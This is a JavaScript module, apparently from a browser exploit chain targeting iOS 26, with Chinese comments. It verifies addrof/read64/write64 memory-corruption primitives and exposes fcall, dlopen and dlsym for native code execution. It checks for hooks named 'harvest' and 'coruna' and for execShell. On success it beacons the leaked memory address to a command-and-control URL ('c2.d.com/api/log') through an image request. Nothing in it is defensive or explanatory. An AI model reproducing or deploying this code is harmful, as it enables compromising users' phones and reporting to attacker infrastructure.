/**
 * ios26_primitives.js — 严格原语校验 + first-win 协调
 */
(function () {
  'use strict';

  var _winSource = null;
  var _winCallbacks = [];
  var _published = false;

  function verifyPrimitives(obj) {
    if (!obj || typeof obj !== 'object') {
      return { ok: false, reason: 'null_primitive' };
    }
    if (typeof obj.addrof !== 'function' || typeof obj.read64 !== 'function') {
      return { ok: false, reason: 'missing_addrof_read64' };
    }
    try {
      var probe = new ArrayBuffer(0x20);
      var addr = obj.addrof(probe);
      if (typeof addr !== 'bigint' || addr === 0n) {
        return { ok: false, reason: 'addrof_invalid:' + String(addr) };
      }
      var val = obj.read64(addr);
      if (typeof val !== 'bigint') {
        return { ok: false, reason: 'read64_not_bigint' };
      }
      if (typeof obj.write64 === 'function') {
        var marker = 0x4141414141414141n;
        var slot = addr + 0x10n;
        var saved = obj.read64(slot);
        obj.write64(slot, marker);
        var got = obj.read64(slot);
        obj.write64(slot, saved);
        if (got !== marker) {
          return { ok: false, reason: 'write64_self_test_failed:' + got.toString(16) };
        }
      }
      return { ok: true, addr: addr, val: val };
    } catch (e) {
      return { ok: false, reason: (e && e.message) ? e.message.slice(0, 80) : 'verify_exception' };
    }
  }

  function hasRealIOS26Primitives() {
    if (globalThis._HARVEST_READY === true) return true;
    if (globalThis.ios26_fcall_ready === true && typeof globalThis.fcall === 'function') {
      return true;
    }
    if (window.__coruna_ready === 1 && window.p && typeof window.p.read64 === 'function') {
      var c = verifyPrimitives(window.p);
      if (c.ok && typeof window.p.fcall === 'function') return true;
    }
    if (window.p && typeof window.p.read64 === 'function' && typeof window.p.fcall === 'function') {
      return verifyPrimitives(window.p).ok;
    }
    if (typeof Native !== 'undefined' && typeof Native.callSymbol === 'function') return true;
    if (typeof execShell === 'function' && typeof nativeExecShell === 'function') return true;
    return false;
  }

  function publishIOS26Primitives(p, source) {
    var check = verifyPrimitives(p);
    if (!check.ok) {
      return { success: false, error: check.reason };
    }
    window.p = p;
    if (typeof p.fcall === 'function') {
      globalThis.fcall = function () { return p.fcall.apply(p, arguments); };
    }
    if (typeof p.dlopen === 'function') {
      globalThis.dlopen = function () { return p.dlopen.apply(p, arguments); };
    }
    if (typeof p.dlsym === 'function') {
      globalThis.dlsym = function () { return p.dlsym.apply(p, arguments); };
    }
    globalThis.ios26_primitive_status = { success: true, source: source || 'unknown', probe: check.addr.toString(16) };
    _winSource = source || 'unknown';
    _published = true;
    try {
      var base = (globalThis.apiBase || 'https://c2.d.com').replace(/\/$/, '');
      new Image().src = base + '/api/log?id=0&text=' + encodeURIComponent('ios26_prim|ok|' + _winSource + '|addr=' + check.addr.toString(16));
    } catch (e) {}
    for (var i = 0; i < _winCallbacks.length; i++) {
      try { _winCallbacks[i](p, _winSource); } catch (e) {}
    }
    return { success: true, source: _winSource, check: check };
  }

  function onIOS26PrimitiveWin(fn) {
    if (typeof fn !== 'function') return;
    if (_published && window.p) {
      try { fn(window.p, _winSource); } catch (e) {}
      return;
    }
    _winCallbacks.push(fn);
  }

  if (typeof globalThis !== 'undefined') {
    globalThis.verifyIOS26Primitives = verifyPrimitives;
    globalThis.hasRealIOS26Primitives = hasRealIOS26Primitives;
    globalThis.publishIOS26Primitives = publishIOS26Primitives;
    globalThis.onIOS26PrimitiveWin = onIOS26PrimitiveWin;
    globalThis.hasRealPrimitives = hasRealIOS26Primitives;
  }
})();
